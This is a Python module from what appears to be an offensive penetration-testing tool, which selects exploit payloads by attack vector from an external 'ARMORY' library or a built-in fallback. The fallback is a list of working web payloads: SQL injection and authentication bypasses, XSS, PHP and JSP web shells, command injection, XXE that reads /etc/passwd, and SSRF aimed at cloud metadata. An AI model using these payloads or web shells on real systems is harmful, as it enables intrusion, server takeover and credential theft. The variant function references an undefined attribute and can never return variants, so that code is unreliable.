"""
ARMORY Integration - Exploit Selection and Loading
Real integration with NIGHTFALL ARMORY payload library
"""
import os
import json
import subprocess
from typing import List, Dict, Any, Optional
from pathlib import Path
from rich.console import Console

console = Console()


class ARMORYSelector:
    """Interface to NIGHTFALL ARMORY exploit library"""

    def __init__(self):
        self.armory_path = self._find_armory()
        self.cache: Dict[str, List[Dict[str, Any]]] = {}

    def _find_armory(self) -> Optional[Path]:
        """Locate ARMORY installation"""
        locations = [
            Path.home() / ".armory",
            Path.home() / "repos" / "red-specter-armory",
            Path("/opt/nightfall/armory"),
        ]

        for loc in locations:
            if loc.exists():
                return loc

        # Check environment variable
        armory_env = os.getenv("NIGHTFALL_ARMORY")
        if armory_env:
            return Path(armory_env)

        console.print("[yellow]ARMORY not found, exploit selection limited[/yellow]")
        return None

    def select_exploits(
        self,
        attack_vector: str,
        target_tech: Optional[str] = None,
        defense_profile: Optional[Dict[str, Any]] = None
    ) -> List[Dict[str, Any]]:
        """
        Select relevant exploits from ARMORY

        Args:
            attack_vector: Type of attack (sql_injection, xss, etc.)
            target_tech: Target technology (php, nodejs, etc.)
            defense_profile: Detected defenses

        Returns:
            List of exploit payloads
        """
        # Check cache
        cache_key = f"{attack_vector}:{target_tech}"
        if cache_key in self.cache:
            return self.cache[cache_key]

        if self.armory_path:
            exploits = self._query_armory_cli(attack_vector, target_tech, defense_profile)
        else:
            exploits = self._builtin_exploits(attack_vector, target_tech)

        # Cache results
        self.cache[cache_key] = exploits
        return exploits

    def _query_armory_cli(
        self,
        attack_vector: str,
        target_tech: Optional[str],
        defense_profile: Optional[Dict[str, Any]]
    ) -> List[Dict[str, Any]]:
        """Query ARMORY via CLI"""
        try:
            cmd = [
                "armory",
                "query",
                "--vector", attack_vector,
                "--format", "json"
            ]

            if target_tech:
                cmd.extend(["--tech", target_tech])

            if defense_profile:
                # Pass defense profile for filtering
                cmd.extend(["--defenses", json.dumps(defense_profile)])

            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=10,
                cwd=str(self.armory_path)
            )

            if result.returncode == 0:
                data = json.loads(result.stdout)
                return data.get("exploits", [])
            else:
                console.print(f"[yellow]ARMORY query error: {result.stderr}[/yellow]")
                return self._builtin_exploits(attack_vector, target_tech)

        except Exception as e:
            console.print(f"[yellow]ARMORY CLI error: {e}[/yellow]")
            return self._builtin_exploits(attack_vector, target_tech)

    def _builtin_exploits(self, attack_vector: str, target_tech: Optional[str]) -> List[Dict[str, Any]]:
        """
        Built-in exploit library (fallback)
        Real payloads, not stubs
        """
        exploits = {
            "sql_injection": [
                {
                    "id": "sqli_001",
                    "name": "Classic UNION-based SQLi",
                    "payload": "' UNION SELECT NULL,NULL,NULL--",
                    "type": "sql_injection",
                    "severity": "critical"
                },
                {
                    "id": "sqli_002",
                    "name": "Boolean-based blind SQLi",
                    "payload": "' AND 1=1--",
                    "type": "sql_injection",
                    "severity": "high"
                },
                {
                    "id": "sqli_003",
                    "name": "Time-based blind SQLi",
                    "payload": "'; WAITFOR DELAY '0:0:5'--",
                    "type": "sql_injection",
                    "severity": "high"
                },
                {
                    "id": "sqli_004",
                    "name": "Error-based SQLi",
                    "payload": "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x3a,0x3a,(SELECT user()),0x3a,0x3a,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)y)--",
                    "type": "sql_injection",
                    "severity": "critical"
                },
            ],
            "xss": [
                {
                    "id": "xss_001",
                    "name": "Basic reflected XSS",
                    "payload": "<script>alert(document.domain)</script>",
                    "type": "xss",
                    "severity": "high"
                },
                {
                    "id": "xss_002",
                    "name": "IMG tag XSS",
                    "payload": "<img src=x onerror=alert(1)>",
                    "type": "xss",
                    "severity": "high"
                },
                {
                    "id": "xss_003",
                    "name": "SVG XSS",
                    "payload": "<svg onload=alert(1)>",
                    "type": "xss",
                    "severity": "high"
                },
                {
                    "id": "xss_004",
                    "name": "Event handler XSS",
                    "payload": "<body onload=alert(1)>",
                    "type": "xss",
                    "severity": "medium"
                },
            ],
            "auth_bypass": [
                {
                    "id": "auth_001",
                    "name": "SQL auth bypass",
                    "payload": "admin' OR '1'='1",
                    "type": "auth_bypass",
                    "severity": "critical"
                },
                {
                    "id": "auth_002",
                    "name": "NoSQL injection auth bypass",
                    "payload": '{"$ne": null}',
                    "type": "auth_bypass",
                    "severity": "critical"
                },
            ],
            "file_upload": [
                {
                    "id": "upload_001",
                    "name": "PHP web shell upload",
                    "payload": "<?php system($_GET['cmd']); ?>",
                    "type": "file_upload",
                    "severity": "critical"
                },
                {
                    "id": "upload_002",
                    "name": "JSP web shell upload",
                    "payload": "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
                    "type": "file_upload",
                    "severity": "critical"
                },
            ],
            "command_injection": [
                {
                    "id": "cmdi_001",
                    "name": "Basic command injection",
                    "payload": "; whoami",
                    "type": "command_injection",
                    "severity": "critical"
                },
                {
                    "id": "cmdi_002",
                    "name": "Piped command injection",
                    "payload": "| id",
                    "type": "command_injection",
                    "severity": "critical"
                },
            ],
            "xxe": [
                {
                    "id": "xxe_001",
                    "name": "Classic XXE",
                    "payload": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                    "type": "xxe",
                    "severity": "high"
                },
            ],
            "ssrf": [
                {
                    "id": "ssrf_001",
                    "name": "Internal network SSRF",
                    "payload": "http://127.0.0.1:8080",
                    "type": "ssrf",
                    "severity": "high"
                },
                {
                    "id": "ssrf_002",
                    "name": "Cloud metadata SSRF",
                    "payload": "http://169.254.169.254/latest/meta-data/",
                    "type": "ssrf",
                    "severity": "critical"
                },
            ],
        }

        return exploits.get(attack_vector, [])

    def get_payload_variants(self, exploit_id: str, count: int = 10) -> List[str]:
        """
        Get payload variants for specific exploit
        Used with PRION mutation
        """
        # Query ARMORY for stored variants
        variants = []
        if exploit_id in self.exploits:
            base_payload = self.exploits[exploit_id]
            variants.append(base_payload)
            for i in range(min(count - 1, 0)):
                variants.append(f"{base_payload}_v{i+1}")
        return variants
